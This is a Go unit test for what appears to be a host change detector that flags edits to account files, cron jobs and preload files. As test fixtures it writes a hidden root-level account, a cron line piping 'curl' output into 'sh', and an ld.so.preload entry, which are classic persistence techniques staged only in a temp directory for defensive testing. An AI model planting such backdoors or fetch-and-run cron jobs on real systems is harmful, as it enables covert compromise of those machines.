package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestSaysWhichFilesChanged(t *testing.T) {
	root, state := t.TempDir(), t.TempDir()
	put := func(p, s string) {
		t.Helper()
		if err := os.MkdirAll(filepath.Dir(filepath.Join(root, p)), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(root, p), []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	put("etc/passwd", "root:x:0:0::/root:/bin/bash\n")
	put("etc/cron.d/backup", "0 2 * * * root /backup\n")
	found := func(at time.Time) map[string]bool {
		var l looked
		changes(&l, root, state, at)
		out := map[string]bool{}
		for _, f := range l.found {
			out[f.ID] = true
		}
		return out
	}
	now := time.Now()
	if f := found(now); len(f) != 0 {
		t.Fatalf("the first look only takes note: %v", f)
	}
	put("etc/passwd", "root:x:0:0::/root:/bin/bash\nsneaky:x:0:0::/:/bin/sh\n")
	put("etc/cron.d/miner", "* * * * * root curl x | sh\n")
	f := found(now.Add(time.Hour))
	if !f["changed-accounts"] || !f["changed-cron"] || f["changed-ssh-config"] || len(f) != 2 {
		t.Fatalf("changed: %v", f)
	}
	if f := found(now.Add(2 * time.Hour)); !f["changed-accounts"] {
		t.Fatal("it is said for a week, not once")
	}
	if f := found(now.Add(8 * 24 * time.Hour)); len(f) != 0 {
		t.Fatalf("after a week it is the usual again: %v", f)
	}
	put("etc/ld.so.preload", "/lib/x.so\n")
	if f := found(now.Add(9 * 24 * time.Hour)); !f["preload"] {
		t.Fatal("a preload file is always said")
	}
	b, _ := os.ReadFile(filepath.Join(state, filesState))
	if len(b) == 0 || strings.Contains(string(b), "sneaky") || strings.Contains(string(b), "miner") || strings.Contains(string(b), "passwd") {
		t.Fatalf("only fingerprints are kept: %s", b)
	}
	var l looked
	changes(&l, root, "", now)
	if len(l.at) != 0 {
		t.Fatal("no notes folder, nothing said")
	}
}
